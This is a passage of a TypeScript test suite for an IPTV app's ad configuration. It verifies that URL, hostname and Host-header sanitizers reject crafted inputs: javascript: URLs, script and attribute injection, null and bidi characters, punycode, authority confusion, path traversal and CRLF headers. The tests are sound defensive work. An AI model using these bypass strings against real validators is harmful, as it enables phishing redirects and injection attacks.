        monetag: { rewardedEnabled: false, rewardedUrl: 'javascript:alert(1)', rewardedZoneId: 'bad zone!' },
        rewards: {},
      },
      MRS_ADS_CONFIG: {
        testMode: false,
        monetag: { rewarded: { enabled: false, zoneId: null, url: null } },
      },
    };
    const rejectedRuntime = getAdRuntimeConfig();
    assert.equal(rejectedRuntime.monetag.rewardedUrl, null);
    assert.equal(rejectedRuntime.monetag.rewardedZoneId, null);
    assert.equal(rejectedRuntime.rewards.anyRewardedAvailable, false);

    (globalThis as any).window = {
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
        monetag: { rewardedEnabled: false, rewardedUrl: 'https://uplcm.com/4/9912130', rewardedZoneId: '9912130' },
        rewards: {},
      },
      MRS_ADS_CONFIG: {
        testMode: false,
        monetag: { rewarded: { enabled: false, zoneId: null, url: null } },
      },
    };
    const eligibleRuntime = getAdRuntimeConfig();
    assert.equal(eligibleRuntime.monetag.rewardedUrl, 'https://uplcm.com/4/9912130');
    assert.equal(eligibleRuntime.monetag.rewardedZoneId, '9912130');
    assert.equal(eligibleRuntime.rewards.anyRewardedAvailable, true);

    // 4. adSystem fetchDynamicAdConfig(true) clears stale cached rewardedUrl/rewardedZoneId when server clears or rejects them
    (globalThis as any).document = { querySelector: () => null };
    (globalThis as any).window = {
      dispatchEvent: () => true,
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        monetag: {
          rewarded: { enabled: true, zoneId: '9912130', url: 'https://uplcm.com/4/9912130', directZoneUrl: 'https://uplcm.com/4/9912130' },
        },
      },
    };
    (globalThis as any).fetch = async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        ok: true,
        data: {
          testMode: false,
          monetag: {
            rewardedEnabled: false,
            rewardedUrl: 'https://evil.example/phish',
            rewardedZoneId: null,
          },
        },
      }),
    });
    const synced = await fetchDynamicAdConfig(true);
    assert.equal(synced.monetag.rewardedUrl, null);
    assert.equal(synced.monetag.rewardedZoneId, null);
    assert.equal((globalThis as any).window.MRS_ADS_CONFIG.monetag.rewarded.url, null);
    assert.equal((globalThis as any).window.MRS_ADS_CONFIG.monetag.rewarded.directZoneUrl, null);
    assert.equal((globalThis as any).window.MRS_ADS_CONFIG.monetag.rewarded.zoneId, null);
  } finally {
    (globalThis as any).window = origWindow;
    (globalThis as any).document = origDocument;
    (globalThis as any).fetch = origFetch;
  }
});

test('40. Strict URL sanitization, null-aware server/static config sync, and Monetag zone resolution deduplication', async () => {
  const {
    sanitizeDynamicMonetagZones,
    resolveMonetagZoneTargetUrl,
    synchronizeMonetagRewardedConfig,
    sanitizeMonetagRewardedUrlStrict,
  } = await import('../src/lib/monetagConfig.js');
  const { getAdRuntimeConfig } = await import('../src/lib/useAdGate.js');
  const { fetchDynamicAdConfig, getDynamicAdZones, getInterstitialAdZone } = await import('../src/lib/adSystem.js');

  const origWindow = (globalThis as any).window;
  const origDocument = (globalThis as any).document;
  const origFetch = (globalThis as any).fetch;

  try {
    // 1. Stricter URL sanitization rejects obfuscation, control/bidi/zero-width chars, quotes, null bytes, and malformed dots
    const trickyBadUrls = [
      'https://uplcm.com/4/9912130%00',
      'https://uplcm.com/4/9912130\u200B',
      'https://uplcm.com/4/9912130\u202E',
      'https://uplcm.com/4/9912130\u0085',
      'https://uplcm.com/4/9912130<script>',
      'https://uplcm.com/4/9912130"onclick=1',
      'https://uplcm.com./4/9912130',
      'https://sub..uplcm.com/4/9912130',
    ];
    for (const badUrl of trickyBadUrls) {
      assert.equal(isSafeMonetagZoneUrl(badUrl), false, `isSafeMonetagZoneUrl should reject ${JSON.stringify(badUrl)}`);
      assert.equal(sanitizeMonetagRewardedUrlStrict(badUrl), null);

      const sb: any = {
        console, Date, Math, JSON, Promise, Error, parseInt, URL,
        setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
        CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
        addEventListener: () => {}, dispatchEvent: () => true,
        MRS_AD_STATE: 'free',
        MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: false, snippet: null, showFn: null, zoneId: null, url: null } } },
        __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedUrl: badUrl, rewardedZoneId: null }, rewards: {} },
        MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
        localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
        document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
        fetch: async () => ({ ok: false, status: 404, json: async () => ({}) }),
      };
      sb.window = sb;
      vm.runInNewContext(rewardAdsSource, sb, { filename: 'rewardAds.js' });
      assert.equal(sb.MRS_REWARD_ADS.isAvailable().available, false, `rewardAds.js should reject ${JSON.stringify(badUrl)}`);
    }

    // 2. sanitizeDynamicMonetagZones normalizes, filters invalid entries, and deduplicates by zoneId
    const cleanedZones = sanitizeDynamicMonetagZones([
      { zoneId: ' 9912130 ', url: 'https://uplcm.com/4/9912130', label: 'Primary 9912130' },
      { zoneId: '9912130', url: 'https://uplcm.com/4/duplicate-ignored', label: 'Dup' },
      { zoneId: 'bad zone!', url: 'https://uplcm.com/4/11226634' },
      { zoneId: '11683565', url: 'https://evil.example/4/11683565' },
      { zoneId: '11242067', url: 'https://monetag.com/custom/11242067', format: 'interstitial' },
    ]);
    assert.equal(cleanedZones.length, 2);
    assert.equal(cleanedZones[0].zoneId, '9912130');
    assert.equal(cleanedZones[0].url, 'https://uplcm.com/4/9912130');
    assert.equal(cleanedZones[1].zoneId, '11242067');
    assert.equal(cleanedZones[1].url, 'https://monetag.com/custom/11242067');
    assert.equal(cleanedZones[1].format, 'interstitial');

    // 3. resolveMonetagZoneTargetUrl resolves dynamic zone -> canonical zone -> fallback cleanly
    assert.equal(
      resolveMonetagZoneTargetUrl({
        zoneId: '11242067',
        zones: cleanedZones,
      }),
      'https://monetag.com/custom/11242067'
    );
    assert.equal(
      resolveMonetagZoneTargetUrl({
        zoneId: 'invalid zone',
        fallbackZoneId: '11683565',
      }),
      'https://uplcm.com/4/11683565'
    );

    // 4. Null-aware synchronization prevents stale static values leaking through explicit server nulls
    const clearedSync = synchronizeMonetagRewardedConfig(
      { rewardedEnabled: false, rewardedUrl: null, rewardedZoneId: null, rewardedShowFn: null },
      {
        rewarded: {
          enabled: true,
          url: 'https://uplcm.com/4/9912130',
          directZoneUrl: 'https://uplcm.com/4/9912130',
          zoneId: '9912130',
          showFn: 'show_9912130',
        },
      }
    );
    assert.equal(clearedSync.rewardedUrl, null);
    assert.equal(clearedSync.rewardedZoneId, null);
    assert.equal(clearedSync.rewardedShowFn, null);
    assert.equal(clearedSync.rewardedEnabled, false);
    assert.equal(clearedSync.resolvedTargetUrl, null);

    // 5. Server overriding zoneId only (without explicit rewardedUrl) must not reuse stale static URL from another zone
    const zoneOnlyOverrideSync = synchronizeMonetagRewardedConfig(
      { rewardedEnabled: true, rewardedZoneId: '11683565' },
      {
        rewarded: {
          enabled: true,
          url: 'https://uplcm.com/4/9912130',
          zoneId: '9912130',
        },
      }
    );
    assert.equal(zoneOnlyOverrideSync.rewardedZoneId, '11683565');
    assert.equal(zoneOnlyOverrideSync.rewardedUrl, null);
    assert.equal(zoneOnlyOverrideSync.resolvedTargetUrl, 'https://uplcm.com/4/11683565');

    // Same across rewardAds.js and useAdGate.ts
    const openedOverrideUrls: string[] = [];
    const createdEls: Record<string, any> = {};
    let intervalCb: any = null;
    const makeEl = (tag: string, id = '') => {
      const el: any = { tagName: tag.toUpperCase(), id, style: {}, textContent: '', _innerHTML: '', parentNode: { removeChild: () => {} }, setAttribute: () => {}, onclick: null };
      Object.defineProperty(el, 'innerHTML', {
        get: () => el._innerHTML,
        set: (val: string) => {
          el._innerHTML = val;
          if (val.includes('mrs-reward-open-link')) {
            const linkEl: any = { attrs: {}, onclick: null, setAttribute: (k: string, v: string) => { linkEl.attrs[k] = v; } };
            createdEls['mrs-reward-open-link'] = linkEl;
          }
        },
      });
      if (id) createdEls[id] = el;
      return el;
    };
    const overrideSb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL,
      setTimeout: () => 1, clearTimeout: () => {},
      setInterval: (fn: any) => { intervalCb = fn; return 2; }, clearInterval: () => {},
      open: (u: string) => { openedOverrideUrls.push(String(u)); return { closed: false }; },
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      MRS_AD_STATE: 'free',
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: {
          rewarded: { enabled: true, snippet: null, showFn: null, zoneId: '9912130', url: 'https://uplcm.com/4/9912130' },
          directZones: [{ zoneId: '11683565', url: 'https://monetag.com/custom-zone/11683565' }],
        },
      },
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
        monetag: { rewardedEnabled: true, rewardedZoneId: '11683565' },
        rewards: { cooldownMinutes: 180 },
      },
      MRS_ADS: { state: () => overrideSb.MRS_AD_STATE, enterVipMode: () => { overrideSb.MRS_AD_STATE = 'vip'; }, refresh: async () => 'vip' },
      localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      document: {
        readyState: 'complete',
        body: { appendChild: (el: any) => { if (el.id) createdEls[el.id] = el; } },
        createElement: (tag: string) => makeEl(tag),
        getElementById: (id: string) => createdEls[id] || null,
        addEventListener: () => {},
      },
      fetch: async (u: string) => {
        if (u.includes('/api/rewards/start')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { nonce: 'd'.repeat(48), network: 'monetag', minWatchMs: 1000 } }) };
        }
        if (u.includes('/api/rewards/claim')) {
          return { ok: true, status: 200, json: async () => ({ ok: true, data: { token: 'signed-override-reward', plan: 'reward1h', expiresAt: new Date(Date.now() + 3600_000).toISOString() } }) };
        }
        return { ok: false, status: 404, json: async () => ({ ok: false }) };
      },
    };
    overrideSb.window = overrideSb;
    vm.runInNewContext(rewardAdsSource, overrideSb, { filename: 'rewardAds.js' });
    const startP = overrideSb.MRS_REWARD_ADS.startAndWatch('monetag');
    await new Promise((r) => setTimeout(r, 20));
    assert.equal(openedOverrideUrls[0], 'https://monetag.com/custom-zone/11683565');
    intervalCb();
    await startP;

    // 6. Verify interstitial zone resolution avoids stale static URL mismatch and deduplicates dynamic zones
    (globalThis as any).document = { querySelector: () => null };
    (globalThis as any).window = {
      dispatchEvent: () => true,
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
        monetag: {
          interstitialZoneId: '11683565',
          rewardedEnabled: false,
          rewardedUrl: null,
          rewardedZoneId: null,
          zones: [
            { zoneId: '11683565', url: 'https://uplcm.com/4/11683565', label: 'Sports Line' },
            { zoneId: '11683565', url: 'https://uplcm.com/4/duplicate', label: 'Duplicate' },
          ],
        },
        rewards: {},
      },
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: {
          interstitial: { zoneId: '11242067', url: 'https://uplcm.com/4/11242067' },
          rewarded: { enabled: true, zoneId: '9912130', url: 'https://uplcm.com/4/9912130' },
        },
      },
    };
    const runtimeWithServer = getAdRuntimeConfig();
    assert.equal(runtimeWithServer.monetag.interstitialZoneId, '11683565');
    assert.equal(runtimeWithServer.monetag.interstitial?.url, 'https://uplcm.com/4/11683565');
    assert.equal(runtimeWithServer.monetag.zones?.length, 1);
    assert.equal(runtimeWithServer.monetag.rewardedUrl, null);
    assert.equal(runtimeWithServer.monetag.rewardedZoneId, null);
    assert.equal(runtimeWithServer.monetag.rewardedEnabled, false);
    assert.equal(getDynamicAdZones().length, 1);
    assert.equal(getInterstitialAdZone().zoneId, '11683565');
    assert.equal(getInterstitialAdZone().url, 'https://uplcm.com/4/11683565');

    // 7. ad-manager.js clears stale static rewarded config when server payload sends null/invalid values
    (globalThis as any).fetch = async () => ({
      ok: true,
      status: 200,
      json: async () => ({
        ok: true,
        data: {
          testMode: false,
          monetag: {
            rewardedEnabled: false,
            rewardedUrl: 'https://uplcm.com/4/bad%00',
            rewardedZoneId: null,
            rewardedShowFn: null,
            zones: [
              { zoneId: '9912130', url: 'https://uplcm.com/4/9912130' },
              { zoneId: '9912130', url: 'https://uplcm.com/4/dup' },
            ],
          },
        },
      }),
    });
    const syncedAdSys = await fetchDynamicAdConfig(true);
    assert.equal(syncedAdSys.monetag.rewardedUrl, null);
    assert.equal(syncedAdSys.monetag.rewardedZoneId, null);
    assert.equal(syncedAdSys.monetag.zones.length, 1);

    const adMgrSb: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL, isFinite,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      navigator: { userAgent: 'Mozilla/5.0', language: 'en-US' },
      location: { pathname: '/', hash: '' },
      Intl,
      MRS_ADS: { state: () => 'free' },
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        caps: {},
        monetag: {
          rewarded: { enabled: true, url: 'https://uplcm.com/4/9912130', directZoneUrl: 'https://uplcm.com/4/9912130', zoneId: '9912130', showFn: 'show_9912130' },
        },
      },
      localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      document: {
        readyState: 'complete',
        documentElement: { getAttribute: () => null },
        body: { appendChild: () => {}, removeChild: () => {} },
        head: { appendChild: () => {} },
        createElement: () => ({
          style: {},
          setAttribute: () => {},
          addEventListener: () => {},
          removeEventListener: () => {},
          querySelector: () => null,
          querySelectorAll: () => [],
          innerHTML: '',
          appendChild: () => {},
          removeChild: () => {},
        }),
        querySelector: () => null,
        querySelectorAll: () => [],
        getElementById: () => null,
        addEventListener: () => {},
      },
      fetch: async () => ({
        ok: true,
        json: async () => ({
          ok: true,
          data: {
            testMode: false,
            monetag: {
              rewardedEnabled: false,
              rewardedUrl: null,
              rewardedZoneId: null,
              rewardedShowFn: null,
              zones: [
                { zoneId: '11683565', url: 'https://uplcm.com/4/11683565' },
                { zoneId: '11683565', url: 'https://uplcm.com/4/dup-11683565' },
              ],
            },
          },
        }),
      }),
    };
    adMgrSb.window = adMgrSb;
    vm.runInNewContext(adManagerSource, adMgrSb, { filename: 'ad-manager.js' });
    const mgrConfig = await adMgrSb.MRS_ADS_REFRESH_CONFIG();
    await new Promise((r) => setTimeout(r, 10));
    assert.equal(mgrConfig.monetag.rewardedUrl, null);
    assert.equal(mgrConfig.monetag.rewardedZoneId, null);
    assert.equal(mgrConfig.monetag.zones.length, 1);
    assert.equal(adMgrSb.MRS_ADS_CONFIG.monetag.rewarded.url, null);
    assert.equal(adMgrSb.MRS_ADS_CONFIG.monetag.rewarded.directZoneUrl, null);
    assert.equal(adMgrSb.MRS_ADS_CONFIG.monetag.rewarded.zoneId, null);
    assert.equal(adMgrSb.MRS_ADS_CONFIG.monetag.rewarded.showFn, null);
    assert.equal(adMgrSb.MRS_ADS_CONFIG.monetag.rewarded.enabled, false);
  } finally {
    (globalThis as any).window = origWindow;
    (globalThis as any).document = origDocument;
    (globalThis as any).fetch = origFetch;
  }
});

test('41. Hardened Monetag sanitization blocks host/path traversal, punycode, scheme differentials, and centralizes zone resolution', async () => {
  const {
    isApprovedMonetagHostname,
    resolveMonetagInterstitialConfig,
    resolveMonetagCoreZoneIds,
    sanitizeDynamicMonetagZones,
  } = await import('../src/lib/monetagConfig.js');
  const { getAdRuntimeConfig } = await import('../src/lib/useAdGate.js');
  const { getInterstitialAdZone } = await import('../src/lib/adSystem.js');

  const origWindow = (globalThis as any).window;
  const origDocument = (globalThis as any).document;
  const origFetch = (globalThis as any).fetch;
  const origEnvRewardUrl = process.env.MONETAG_REWARDED_URL;

  try {
    // 1. Hostname validator rejects punycode, trailing/double dots, non-DNS chars, and non-Monetag hosts
    const badHosts = [
      '',
      'uplcm.com.',
      '.uplcm.com',
      'sub..uplcm.com',
      'xn--uplcm-abc.com',
      'xn--test.uplcm.com',
      'uplcm.com@evil.example',
      'uplcm.com:443',
      'uplcm.com\\evil',
      'evil-uplcm.com',
      '127.0.0.1',
    ];
    for (const h of badHosts) {
      assert.equal(isApprovedMonetagHostname(h), false, `Host should be rejected: ${JSON.stringify(h)}`);
    }
    assert.equal(isApprovedMonetagHostname('uplcm.com'), true);
    assert.equal(isApprovedMonetagHostname('cdn.uplcm.com'), true);
    assert.equal(isApprovedMonetagHostname('monetag.com'), true);
    assert.equal(isApprovedMonetagHostname('edge.monetag.com'), true);

    // 2. Malicious URLs (scheme differential, authority confusion, punycode, path traversal, encoded bytes, non-ASCII)
    const maliciousUrls = [
      'https:uplcm.com/4/11226634',
      'https://uplcm.com\\@evil.example/4/11226634',
      'https://uplcm.com%40evil.example/4/11226634',
      'https://xn--uplcm-abc.com/4/11226634',
      'https://xn--test.uplcm.com/4/11226634',
      'https://uplcm.com/4/../evil',
      'https://uplcm.com/4/%2e%2e/evil',
      'https://uplcm.com//evil.example',
      'https://uplcm.com/4/9912130%0a',
      'https://uplcm.com/4/9912130%7f',
      'https://uplcm.com/4/9912130%3cscript%3e',
      'https://uplcm.com/4/9912130%22',
      'https://uplcm.com/4/9912130%5c',
      'https://uplcm.com/4/9912130é',
    ];

    for (const badUrl of maliciousUrls) {
      assert.equal(isSafeMonetagZoneUrl(badUrl), false, `isSafeMonetagZoneUrl should reject ${JSON.stringify(badUrl)}`);

      // Backend config.js must reject badUrl and fall back monetagRewardedUrl to ''
      process.env.MONETAG_REWARDED_URL = badUrl;
      const cfgMod: any = await import(`../server/mrs-iptv-backend/src/config.js?t=${Date.now()}-${Math.random()}`);
      assert.equal(
        cfgMod.config.rewards.monetagRewardedUrl,
        '',
        `config.js should reject MONETAG_REWARDED_URL=${badUrl}`
      );
    }

    process.env.MONETAG_REWARDED_URL = 'https://uplcm.com/4/9912130';
    const validCfgMod: any = await import(`../server/mrs-iptv-backend/src/config.js?t=${Date.now()}-valid`);
    assert.equal(validCfgMod.config.rewards.monetagRewardedUrl, 'https://uplcm.com/4/9912130');

    // 3. Express admin & public endpoints reject malicious URLs and keep centralized config intact
    const app = express();
    app.use(express.json());
    app.use(createAdsRouter());
    const server = app.listen(0);
    const port = (server.address() as any).port;

    try {
      for (const badUrl of maliciousUrls.slice(0, 6)) {
        const toggleRes = await fetch(`http://127.0.0.1:${port}/api/admin/rewards/toggle`, {
          method: 'POST',
          headers: { 'Content-Type': 'application/json', 'x-admin-token': process.env.ADMIN_TOKEN! },
          body: JSON.stringify({ enabled: true, monetagRewardedUrl: badUrl }),
        });
        assert.equal(toggleRes.status, 400, `toggle should reject ${badUrl}`);

        const putRes = await fetch(`http://127.0.0.1:${port}/api/admin/ads/config`, {
          method: 'PUT',
          headers: { 'Content-Type': 'application/json', 'x-admin-token': process.env.ADMIN_TOKEN! },
          body: JSON.stringify({ monetag: { rewardedUrl: badUrl } }),
        });
        assert.equal(putRes.status, 400, `PUT config should reject ${badUrl}`);
      }

      const cfgRes = await fetch(`http://127.0.0.1:${port}/api/ads/config`);
      assert.equal(cfgRes.status, 200);
      const cfgJson: any = await cfgRes.json();
      assert.equal(cfgJson.ok, true);
      assert.ok(isSafeMonetagZoneUrl(cfgJson.data.monetag.interstitial?.url));
      assert.ok(isSafeMonetagZoneUrl(cfgJson.data.monetag.vignette?.url));
      assert.ok(isSafeMonetagZoneUrl(cfgJson.data.monetag.popunder?.url));
    } finally {
      await new Promise<void>((resolve) => server.close(() => resolve()));
    }

    // 4. Centralized zone resolution helpers prevent stale URL mismatch & match useAdGate + adSystem
    const resolvedInterstitial = resolveMonetagInterstitialConfig(
      {
        interstitialZoneId: '11683565',
        interstitial: { zoneId: '11242067', url: 'https://uplcm.com/4/stale-url' },
      },
      {
        interstitial: { zoneId: '11242067', url: 'https://uplcm.com/4/11242067' },
        directZones: [{ zoneId: '11683565', url: 'https://monetag.com/live/11683565' }],
      }
    );
    assert.equal(resolvedInterstitial.zoneId, '11683565');
    assert.equal(resolvedInterstitial.url, 'https://monetag.com/live/11683565');

    const resolvedCore = resolveMonetagCoreZoneIds(
      {
        verificationId: 'invalid verification!',
        vignetteZoneId: '11242069',
        interstitialZoneId: '11683565',
        popunderZoneId: '11230440',
      },
      {
        verificationId: MONETAG_DEFAULT_VERIFICATION_ID,
        vignette: { zoneId: '11242067', url: 'https://uplcm.com/4/11242067' },
        interstitial: { zoneId: '11242067', url: 'https://uplcm.com/4/11242067' },
        popunder: { zoneId: '11226634', url: 'https://uplcm.com/4/11226634' },
        directZones: [{ zoneId: '11683565', url: 'https://monetag.com/live/11683565' }],
      }
    );
    assert.equal(resolvedCore.verificationId, MONETAG_DEFAULT_VERIFICATION_ID);
    assert.equal(resolvedCore.vignetteZoneId, '11242069');
    assert.equal(resolvedCore.vignetteUrl, 'https://uplcm.com/4/11242069');
    assert.equal(resolvedCore.interstitialZoneId, '11683565');
    assert.equal(resolvedCore.interstitialUrl, 'https://monetag.com/live/11683565');
    assert.equal(resolvedCore.popunderZoneId, '11230440');
    assert.equal(resolvedCore.popunderUrl, 'https://uplcm.com/4/11230440');

    // sanitizeDynamicMonetagZones strips invisible control/bidi chars from label and rejects malicious URLs
    const sanitizedList = sanitizeDynamicMonetagZones([
      { id: 'bad id!', zoneId: '9912130', url: 'https://uplcm.com/4/9912130', label: 'VIP\u202ELine\u0007' },
      { zoneId: '11683565', url: 'https://uplcm.com/4/../evil' },
      { zoneId: '11242067', url: 'https:uplcm.com/4/11242067' },
    ]);
    assert.equal(sanitizedList.length, 1);
    assert.equal(sanitizedList[0].id, 'uplcm-9912130');
    assert.equal(sanitizedList[0].label, 'VIPLine');

    // Runtime consistency across useAdGate & adSystem
    (globalThis as any).document = { querySelector: () => null };
    (globalThis as any).window = {
      dispatchEvent: () => true,
      __MRS_ADS_SERVER_CONFIG: {
        testMode: false,
        monetag: {
          interstitialZoneId: '11683565',
          zones: [{ zoneId: '11683565', url: 'https://monetag.com/live/11683565' }],
        },
        rewards: {},
      },
      MRS_ADS_CONFIG: {
        apiBaseUrl: '',
        testMode: false,
        monetag: {
          interstitial: { zoneId: '11242067', url: 'https://uplcm.com/4/11242067' },
        },
      },
    };
    assert.equal(getAdRuntimeConfig().monetag.interstitial?.url, 'https://monetag.com/live/11683565');
    assert.equal(getInterstitialAdZone().url, 'https://monetag.com/live/11683565');

    // 5. ad-gate.js catches trailing-dot, backslash, & scheme-differential ad URLs when VIP/pending
    const vipToken = signToken({ kind: 'vip', sub: 'test-dev-41', exp: Date.now() + 3600_000 });
    const futureExp = new Date(Date.now() + 3600_000).toISOString();
    const { window: gateSb } = createDomSandbox({
      initialStorage: {
        mrs_vip_entitlement: JSON.stringify({ active: true, token: vipToken, code: 'VIP-41', expiresAt: futureExp }),
        mrs_vip_ads_hint: JSON.stringify({ expiresAt: futureExp }),
        mrs_device_id: 'dev-test-41-abcdefgh',
      },
    });
    gateSb.URL = URL;
    const blockedSchemeDiff = gateSb.open('https:uplcm.com/4/11226634');
    const blockedTrailingDot = gateSb.open('https://uplcm.com./4/11226634');
    const blockedBackslash = gateSb.open('https://uplcm.com\\@evil.example/4/11226634');
    assert.equal(blockedSchemeDiff, null);
    assert.equal(blockedTrailingDot, null);
    assert.equal(blockedBackslash, null);

    // 6. rewardAds.js & ad-manager.js reject malicious URLs & filter invalid zones consistently
    for (const badUrl of ['https:uplcm.com/4/9912130', 'https://uplcm.com/4/../evil', 'https://xn--uplcm-abc.com/4/9912130']) {
      const rSb: any = {
        console, Date, Math, JSON, Promise, Error, parseInt, URL,
        setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
        CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
        addEventListener: () => {}, dispatchEvent: () => true,
        MRS_AD_STATE: 'free',
        MRS_ADS_CONFIG: { apiBaseUrl: '', testMode: false, monetag: { rewarded: { enabled: false, snippet: null, showFn: null, zoneId: null, url: null } } },
        __MRS_ADS_SERVER_CONFIG: { testMode: false, monetag: { rewardedEnabled: false, rewardedUrl: badUrl, rewardedZoneId: null }, rewards: {} },
        MRS_ADS: { state: () => 'free', enterVipMode: () => {}, refresh: async () => 'free' },
        localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
        document: { readyState: 'complete', body: { appendChild: () => {} }, createElement: () => ({ style: {}, setAttribute: () => {}, innerHTML: '' }), getElementById: () => null, addEventListener: () => {} },
        fetch: async () => ({ ok: false, status: 404, json: async () => ({}) }),
      };
      rSb.window = rSb;
      vm.runInNewContext(rewardAdsSource, rSb, { filename: 'rewardAds.js' });
      assert.equal(rSb.MRS_REWARD_ADS.isAvailable().available, false, `rewardAds.js should reject ${badUrl}`);
    }

    const mgrSb41: any = {
      console, Date, Math, JSON, Promise, Error, parseInt, URL, isFinite,
      setTimeout: () => 1, clearTimeout: () => {}, setInterval: () => 2, clearInterval: () => {},
      CustomEvent: class CustomEvent { type: string; detail: any; constructor(t: string, o?: any) { this.type = t; this.detail = o?.detail; } },
      addEventListener: () => {}, dispatchEvent: () => true,
      navigator: { userAgent: 'Mozilla/5.0', language: 'en-US' },
      location: { pathname: '/', hash: '' },
      Intl,
      MRS_ADS: { state: () => 'free' },
      MRS_ADS_CONFIG: { apiBaseUrl: '', caps: {}, monetag: {} },
      localStorage: { getItem: () => null, setItem: () => {}, removeItem: () => {} },
      document: {
        readyState: 'complete',
        documentElement: { getAttribute: () => null },
        body: { appendChild: () => {}, removeChild: () => {} },
        head: { appendChild: () => {} },
        createElement: () => ({
          style: {},
          setAttribute: () => {},
          addEventListener: () => {},
          removeEventListener: () => {},
          querySelector: () => null,
          querySelectorAll: () => [],
          innerHTML: '',
          appendChild: () => {},
          removeChild: () => {},
        }),
        querySelector: () => null,
        querySelectorAll: () => [],
        getElementById: () => null,
        addEventListener: () => {},
      },
      fetch: async () => ({
        ok: true,
        json: async () => ({
          ok: true,
          data: {
            testMode: false,
            monetag: {
              rewardedEnabled: false,
              rewardedUrl: 'https://uplcm.com/4/../evil',
              rewardedZoneId: null,
              rewardedShowFn: null,
              zones: [
                { zoneId: 'bad id!', url: 'https://uplcm.com/4/11226634', label: 'Bad Id' },
                { zoneId: '11683565', url: 'https://xn--uplcm-abc.com/4/11683565', label: 'Punycode' },
                { zoneId: '9912130', url: 'https://uplcm.com/4/%2e%2e/evil', label: 'Traversal' },
                { zoneId: '11242067', url: 'https://uplcm.com/4/11242067', label: 'Clean\u202ELabel\u0007' },
              ],
            },
          },
        }),
      }),
    };
    mgrSb41.window = mgrSb41;
    vm.runInNewContext(adManagerSource, mgrSb41, { filename: 'ad-manager.js' });
    const synced41 = await mgrSb41.MRS_ADS_REFRESH_CONFIG();
    assert.equal(synced41.monetag.rewardedUrl, null);
    assert.equal(synced41.monetag.zones.length, 1);
    assert.equal(synced41.monetag.zones[0].zoneId, '11242067');
    assert.equal(synced41.monetag.zones[0].label, 'CleanLabel');
  } finally {
    if (origEnvRewardUrl === undefined) delete process.env.MONETAG_REWARDED_URL;
    else process.env.MONETAG_REWARDED_URL = origEnvRewardUrl;
    (globalThis as any).window = origWindow;
    (globalThis as any).document = origDocument;
    (globalThis as any).fetch = origFetch;
  }
});

test('42. Host header schema validation, matrix/double-encoded/fragment URL blocking, and sanitizeMonetagCoreSchema', async () => {
  const {
    parseSafeHttpHostHeader,
    isApprovedMonetagHostHeader,
    isApprovedSiteHostHeader,
    hasUnsafePathSegments,
    sanitizeMonetagCoreSchema,
  } = await import('../src/lib/monetagConfig.js');

  const origEnvRewardUrl = process.env.MONETAG_REWARDED_URL;

  try {
    // 1. parseSafeHttpHostHeader rejects spoofed, malformed, multi-value, punycode, and invalid port hosts
    const badHostHeaders = [
      '',
      'evil.com, uplcm.com',
      'uplcm.com@evil.com',
      'uplcm.com/path',
      'uplcm.com\\evil',
      'uplcm.com?x=1',
      'uplcm.com#frag',
      'uplcm.com;foo',
      'uplcm.com%0d%0a',
      'uplcm.com:0',
      'uplcm.com:080',
      'uplcm.com:65536',
      'uplcm.com:80:443',
      'xn--uplcm-abc.com',
      'sub..uplcm.com',
      '.uplcm.com',
      'uplcm.com.',
      'bad host.com',
    ];
    for (const h of badHostHeaders) {
      assert.equal(parseSafeHttpHostHeader(h), null, `Host header should be rejected: ${JSON.stringify(h)}`);
      assert.equal(isApprovedMonetagHostHeader(h), false);
      assert.equal(isApprovedSiteHostHeader(h, ['https://shahin-iptv.ai.studio']), false);
    }

    assert.deepEqual(parseSafeHttpHostHeader('UPLCM.COM'), { host: 'uplcm.com', hostname: 'uplcm.com', port: null });
    assert.deepEqual(parseSafeHttpHostHeader('localhost:3000'), { host: 'localhost:3000', hostname: 'localhost', port: 3000 });
    assert.equal(isApprovedMonetagHostHeader('uplcm.com'), true);
    assert.equal(isApprovedMonetagHostHeader('cdn.monetag.com'), true);
    assert.equal(isApprovedMonetagHostHeader('uplcm.com:8443'), false);
    assert.equal(isApprovedMonetagHostHeader('evil.com'), false);

    assert.equal(isApprovedSiteHostHeader('shahin-iptv.ai.studio', ['https://shahin-iptv.ai.studio']), true);
    assert.equal(isApprovedSiteHostHeader('ais-pre-abc.asia-east1.run.app', ['https://shahin-iptv.ai.studio']), true);
    assert.equal(isApprovedSiteHostHeader('evil-site.example', ['https://shahin-iptv.ai.studio']), false);
    assert.equal(isApprovedSiteHostHeader('localhost:3000', ['https://shahin-iptv.ai.studio']), false);
    assert.equal(isApprovedSiteHostHeader('localhost:3000', ['http://localhost:3000']), true);

